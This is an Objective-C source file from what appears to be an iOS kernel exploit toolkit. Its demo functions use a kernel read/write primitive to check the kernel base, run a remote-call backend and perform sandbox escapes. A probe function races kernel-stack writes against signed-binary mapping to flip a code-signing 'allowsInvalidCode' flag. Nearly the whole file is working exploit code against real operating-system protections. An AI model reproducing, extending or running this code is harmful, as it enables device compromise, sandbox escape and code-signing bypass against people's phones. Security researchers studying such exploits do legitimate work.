#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>

#import <os/log.h>

static void DemoLog(NSString* line) {
    os_log_info(OS_LOG_DEFAULT, "[Demo] %{public}@", line);
    NSLog(@"[Demo] %@", line);
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}


void DemoRunSbxEscape(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBX krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"SBX krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBX RemoteCall layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      DemoLog(@"SBX RemoteCall layout resolved OK");
      NSError* error = nil;
      BOOL passed = krw_duo_sbx_escape(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"SBX RemoteCall retained unsafe state; restoring socket carrier anyway before exit");
          passed = NO;
      }
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBX KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX ESCAPE PASS");
      finish(passed);
    });
}


void DemoRunSbxKrw(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      int status = krw_init(^(NSString* line) { DemoLog(line); });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"SBK krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSString* layoutErr = nil;
      if (!RCDemoResolveTarget(&layoutErr)) {
          DemoLog([NSString stringWithFormat:@"SBK layout failed: %@", layoutErr ?: @"unknown"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* error = nil;
      BOOL passed = krw_duo_patch_sbx_krw(^(NSString* line) { DemoLog(line); }, &error);
      if (!passed) DemoLog([NSString stringWithFormat:@"SBX KRW ESCAPE FAILED: %@", error.localizedDescription ?: @"unknown"]);
      if (krw_deinit() != KRWStatusOK) {
          DemoLog(@"SBK KRW cleanup failed");
          passed = NO;
      }
      if (passed) DemoLog(@"SBX KRW ESCAPE PASS");
      finish(passed);
    });
}

#import <pthread.h>
#import <mach/mach.h>
#import <sys/mman.h>
#import <sys/stat.h>
#import <fcntl.h>
#import <sys/signal.h>
#import <errno.h>
#import <unistd.h>
#import <stdatomic.h>

extern int csops(pid_t pid, unsigned int ops, void* useraddr, size_t usersize);

#define TXMP1_LOG(fmt, ...) do { \
    NSString* _l = [NSString stringWithFormat:(fmt), ##__VA_ARGS__]; \
    NSLog(@"[TXMP1] %@", _l); \
    fprintf(stdout, "[TXMP1] %s\n", [_l UTF8String]); fflush(stdout); \
} while (0)

static uint64_t gKmapMin = 0;
static uint64_t gKmapMax = 0;

static uint64_t P1kRd64(const uint8_t* p) { uint64_t v = 0; memcpy(&v, p, 8); return v; }
static uint32_t P1kRd32(const uint8_t* p) { uint32_t v = 0; memcpy(&v, p, 4); return v; }

static BOOL TXMP1Read(uint64_t addr, void* out, size_t size) {
    if (size == 0) return YES;
    if (addr < 0xffff800000000000ULL) return NO;
    return krw_kreadbuf(addr, out, size) == KRWStatusOK;
}
static uint64_t TXMP1Read64(uint64_t addr) {
    uint64_t v = 0;
    TXMP1Read(addr, &v, 8);
    return v;
}

static volatile int gEStage = 0;
static volatile int gEStop = 0;
static volatile uint64_t gEPort = 0;
static volatile uint64_t gECycles = 0;
static volatile uint64_t gJMapOK = 0, gJMapFail = 0, gJTouchFaults = 0;

static void* P1kWorker(void* arg) {
    (void)arg;
    gEPort = (uint64_t)pthread_mach_thread_np(pthread_self());
    char exePathBuf[1024];
    char tmpDirBuf[1024];
    memset(exePathBuf, 0, sizeof(exePathBuf));
    memset(tmpDirBuf, 0, sizeof(tmpDirBuf));
    @autoreleasepool {
        NSString* exePath = [[NSBundle mainBundle] executablePath];
        if (exePath) strlcpy(exePathBuf, [exePath UTF8String], sizeof(exePathBuf));
        NSString* td = NSTemporaryDirectory();
        if (td) strlcpy(tmpDirBuf, [td UTF8String], sizeof(tmpDirBuf));
    }
    int srcFd = exePathBuf[0] ? open(exePathBuf, O_RDONLY) : -1;
    struct stat st;
    uint64_t fsize = 0;
    if (srcFd >= 0 && fstat(srcFd, &st) == 0) fsize = (uint64_t)st.st_size;
    // Full binary size so LC_CODE_SIGNATURE blob at end of Mach-O is included intact
    uint8_t* binBuf = fsize ? (uint8_t*)malloc(fsize) : NULL;
    size_t copied = 0;
    if (binBuf && srcFd >= 0) {
        while (copied < fsize) {
            ssize_t n = read(srcFd, binBuf + copied, fsize - copied);
            if (n <= 0) break;
            copied += (size_t)n;
        }
    }
    if (srcFd >= 0) close(srcFd);
    TXMP1_LOG(@"P1k worker: fsize=%llu readOK=%zu tmpDir=%s", (unsigned long long)fsize, copied, tmpDirBuf);

    gEStage = 1;
    uint64_t cyc = 0, mapOK = 0, mapFail = 0;
    char path[1200];
    while (!gEStop) {
        if (binBuf && copied == fsize && fsize > 0x1000 && tmpDirBuf[0]) {
            snprintf(path, sizeof(path), "%sp1k_%u_%llu.bin", tmpDirBuf, (unsigned int)getpid(), (unsigned long long)cyc);
            int fd = open(path, O_RDWR | O_CREAT | O_TRUNC, 0644);
            if (fd >= 0) {
                // Unlink right away so no directory cleanup needed later; vnode stays alive until close.
                unlink(path);
                ssize_t wn = write(fd, binBuf, (size_t)fsize);
                if (wn == (ssize_t)fsize) {
                    void* p = mmap(NULL, fsize, PROT_READ | PROT_EXEC, MAP_PRIVATE, fd, 0);
                    if (p != MAP_FAILED) {
                        mapOK++;
                        volatile uint8_t b0 = *(volatile uint8_t*)((uint8_t*)p + 0x4000);
                        (void)b0;
                        munmap(p, fsize);
                    } else {
                        mapFail++;
                        // Fallback PROT_READ only to test if PROT_READ triggers sig load without exec
                        void* p2 = mmap(NULL, fsize, PROT_READ, MAP_PRIVATE, fd, 0);
                        if (p2 != MAP_FAILED) { mapOK++; munmap(p2, fsize); }
                    }
                }
                close(fd);
            }
        } else {
            usleep(1000);
        }
        cyc++;
        if ((cyc & 0xf) == 0) { gECycles = cyc; gJMapOK = mapOK; gJMapFail = mapFail; }
    }
    gECycles = cyc; gJMapOK = mapOK; gJMapFail = mapFail;
    if (binBuf) free(binBuf);
    return NULL;
}

typedef struct {
    uint64_t pAddr;
    uint32_t count;
} P1kHot;

void DemoRunTxmProbe1(void (^completion)(BOOL passed)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      TXMP1_LOG(@"TXMP1 PROBE START v1k (fresh-vnode full-signature churn + mode1-only sel41 race)");
      int st = krw_init(^(NSString* line) { TXMP1_LOG(@"krw: %@", line); });
      if (st != KRWStatusOK) {
          TXMP1_LOG(@"krw_init failed cleanly: %@", krw_last_error());
          int ds0 = krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d krw_init_clean_fail", ds0);
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      TXMP1_LOG(@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase);
      gKmapMin = 0xffffff8000000000ULL;
      gKmapMax = 0xffffffff00000000ULL;

      if (!RCDemoResolveTarget(nil)) {
          int dsl = krw_deinit();
          TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d layout_fail", dsl);
          finish(NO);
          return;
      }
      const RCDemoLayout* lay = RCDemoCurrentLayout();
      uint64_t selfProc = 0, selfTask = 0, firstThread = 0, firstTro = 0; uint32_t firstCtid = 0;
      RCDemoResolveProcByPID(getpid(), &selfProc);
      RCDemoResolveTaskForProc(selfProc, &selfTask, &firstThread, &firstTro, &firstCtid);
      uint64_t map = RCDemoPointerForAccess(TXMP1Read64(selfTask + 0x28));
      uint64_t pmap = RCDemoPointerForAccess(TXMP1Read64(map + 0x58));
      uint64_t txmAS = RCDemoPointerForAccess(TXMP1Read64(pmap + 0x88));
      uint64_t procRO = RCDemoPointerForAccess(TXMP1Read64(selfProc + 0x18));
      uint32_t csflags0 = 0;
      TXMP1Read(procRO + 0x24, &csflags0, 4);
      uint16_t asType24 = 0xffff;
      TXMP1Read(txmAS + 0x24, &asType24, 2);
      uint8_t allow0 = 0;
      TXMP1Read(txmAS + 0x30, &allow0, 1);
      TXMP1_LOG(@"txmAS=%#llx type24=%u allow0=%u csflags=%#x pmap=%#llx", (unsigned long long)txmAS, asType24, allow0, csflags0, (unsigned long long)pmap);

      gEStage = 0; gEStop = 0; gEPort = 0; gECycles = 0; gJMapOK = 0; gJMapFail = 0;
      pthread_t wth;
      pthread_create(&wth, NULL, P1kWorker, NULL);
      for (int i = 0; i < 4000 && gEStage != 1; i++) usleep(1000);
      for (int i = 0; i < 2000 && gEPort == 0; i++) usleep(1000);
      __sync_synchronize();

      uint64_t wThreadPort = 0;
      BOOL rok = RCDemoResolvePortKobject(lay->self_task, (mach_port_t)gEPort, &wThreadPort);
      uint64_t ksBase = 0;
      if (rok && wThreadPort >= gKmapMin && wThreadPort < gKmapMax) {
          uint64_t ksRaw = TXMP1Read64(wThreadPort + 0xf0);
          uint64_t ssRaw = TXMP1Read64(wThreadPort + 0x150);
          uint64_t ssCanon = RCDemoPointerForAccess(ssRaw);
          if ((ksRaw & 0x3fffULL) == 0 && ksRaw >= gKmapMin && ksRaw + 0x4000 <= gKmapMax && ssCanon >= ksRaw && ssCanon < ksRaw + 0x4000) {
              ksBase = ksRaw;
          }
      }
      TXMP1_LOG(@"wThreadPort=%#llx ksBase=%#llx verified=%d", (unsigned long long)wThreadPort, (unsigned long long)ksBase, ksBase != 0);

      uint8_t* buf = (uint8_t*)malloc(0x4000);
      // Hot candidate table of mode1 pAddr slots with frequency counts
      P1kHot hot[128];
      for (int i = 0; i < 128; i++) { hot[i].pAddr = 0; hot[i].count = 0; }
      int hotUsed = 0;

      uint32_t selHist[64]; memset(selHist, 0, sizeof(selHist));
      uint64_t strictSeen = 0, m1Seen = 0, wOK = 0;
      BOOL hit = NO;
      uint8_t allowAfter = allow0;
      const uint64_t modQ0 = 0x0100000000000029ULL; // sel=41, b4..5=0, failure_fatal=0 (b6=0), failure_silent=1 (b7=1)

      struct timespec tsStart, tsNow, tsLog;
      clock_gettime(CLOCK_MONOTONIC, &tsStart);
      tsLog = tsStart;
      int snapCount = 0;

      if (ksBase && asType24 != 1) {
          while (!hit) {
              snapCount++;
              if (krw_kreadbuf(ksBase, buf, 0x4000) == KRWStatusOK) {
                  for (uint32_t o = 0x40; o <= 0x3f80; o += 8) {
                      uint64_t csPtr = P1kRd64(buf + o + 8);
                      if (csPtr != ksBase + o + 0xd8) continue;
                      uint64_t pPtr = P1kRd64(buf + o);
                      if ((pPtr & 7) || pPtr < csPtr || (pPtr - csPtr) > 0x60 || ((pPtr - csPtr) & 0xf)) continue;
                      uint32_t pOff = (uint32_t)(pPtr - ksBase);
                      if (pOff + 0x20 > 0x4000) continue;
                      uint64_t q0 = P1kRd64(buf + pOff);
                      uint32_t sel = (uint32_t)(q0 & 0xffffffffULL);
                      uint32_t na = P1kRd32(buf + pOff + 0xc);
                      uint32_t nout = P1kRd32(buf + pOff + 0x10);
                      if (sel < 1 || sel > 56 || na > 7 || nout > 8) continue;
                      uint64_t regs0 = P1kRd64(buf + o + 0x18);
                      if (regs0 < 0x1000000ULL || regs0 >= 0xffffff0000000000ULL) continue;
                      strictSeen++;
                      selHist[sel & 63]++;
                      uint32_t csOff = (uint32_t)(csPtr - ksBase);
                      uint64_t c0 = (csOff + 0x10 <= 0x4000) ? P1kRd64(buf + csOff) : 0;
                      if (c0 == txmAS && nout <= 1) {
                          m1Seen++;
                          // add/increment hot entry
                          int idx = -1;
                          for (int k = 0; k < hotUsed; k++) if (hot[k].pAddr == pPtr) { idx = k; break; }
                          if (idx >= 0) hot[idx].count++;
                          else if (hotUsed < 128) { hot[hotUsed].pAddr = pPtr; hot[hotUsed].count = 1; hotUsed++; }
                          else {
                              // replace least frequent entry
                              int minK = 0;
                              for (int k = 1; k < 128; k++) if (hot[k].count < hot[minK].count) minK = k;
                              hot[minK].pAddr = pPtr; hot[minK].count = 1;
                          }
                      }
                  }
              }

              // Hammer hottest candidates (up to top 12 by count) with mode-1 writes ONLY.
              // Select top up to 12 by simple selection over hot[]
              uint64_t usedMaskBits[2] = {0, 0};
              for (int t = 0; t < 12 && !hit; t++) {
                  int bestK = -1;
                  for (int k = 0; k < hotUsed; k++) {
                      BOOL used = (k < 64) ? ((usedMaskBits[0] >> k) & 1) : ((usedMaskBits[1] >> (k - 64)) & 1);
                      if (used || hot[k].pAddr == 0) continue;
                      if (bestK < 0 || hot[k].count > hot[bestK].count) bestK = k;
                  }
                  if (bestK < 0) break;
                  if (bestK < 64) usedMaskBits[0] |= (1ULL << bestK); else usedMaskBits[1] |= (1ULL << (bestK - 64));
                  uint64_t pA = hot[bestK].pAddr;
                  for (int r = 0; r < 24; r++) {
                      if (krw_kwrite64_exact_noreadback(pA, modQ0) == KRWStatusOK) wOK++;
                  }
                  uint8_t ab = 0;
                  if (TXMP1Read(txmAS + 0x30, &ab, 1) && (ab & 1)) {
                      hit = YES; allowAfter = ab;
                      TXMP1_LOG(@"RACE HIT! allowsInvalidCode=%u after wOK=%llu snaps=%d", ab, (unsigned long long)wOK, snapCount);
                      break;
                  }
              }

              clock_gettime(CLOCK_MONOTONIC, &tsNow);
              double elapsed = (double)(tsNow.tv_sec - tsStart.tv_sec) + (double)(tsNow.tv_nsec - tsStart.tv_nsec) / 1e9;
              double sinceLog = (double)(tsNow.tv_sec - tsLog.tv_sec) + (double)(tsNow.tv_nsec - tsLog.tv_nsec) / 1e9;
              if (sinceLog >= 1.0 || hit) {
                  tsLog = tsNow;
                  uint64_t bestP = 0; uint32_t bestC = 0;
                  for (int k = 0; k < hotUsed; k++) if (hot[k].count > bestC) { bestC = hot[k].count; bestP = hot[k].pAddr; }
                  NSString* histStr = @"";
                  for (int s = 1; s <= 56; s++) if (selHist[s]) histStr = [histStr stringByAppendingFormat:@"%u:%u ", s, selHist[s]];
                  TXMP1_LOG(@"t=%.1fs snaps=%d strictSeen=%llu m1Seen=%llu hotUsed=%d bestPoff=%#llx bestCnt=%u wOK=%llu allow=%u cyc=%llu mapOK=%llu mapFail=%llu hist={%@}",
                            elapsed, snapCount, (unsigned long long)strictSeen, (unsigned long long)m1Seen, hotUsed,
                            bestP ? (unsigned long long)(bestP - ksBase) : 0ULL, bestC, (unsigned long long)wOK, allowAfter,
                            (unsigned long long)gECycles, (unsigned long long)gJMapOK, (unsigned long long)gJMapFail, histStr);
              }
              if (elapsed >= 30.0) {
                  TXMP1_LOG(@"race ended 30s wOK=%llu allowByte=%u", (unsigned long long)wOK, allowAfter);
                  break;
              }
          }
      }

      TXMP1Read(txmAS + 0x30, &allowAfter, 1);
      gEStop = 1;
      __sync_synchronize();
      pthread_join(wth, NULL);
      uint32_t csflagsEnd = 0;
      TXMP1Read(procRO + 0x24, &csflagsEnd, 4);
      TXMP1_LOG(@"FINAL allowByte=%u hit=%d cycles=%llu mapOK=%llu mapFail=%llu csflags=%#x (init=%#x)",
                allowAfter, hit, (unsigned long long)gECycles, (unsigned long long)gJMapOK, (unsigned long long)gJMapFail, csflagsEnd, csflags0);
      free(buf);
      int ds = krw_deinit();
      TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d PASS", ds);
      finish(ds == KRWStatusOK);
    });
}
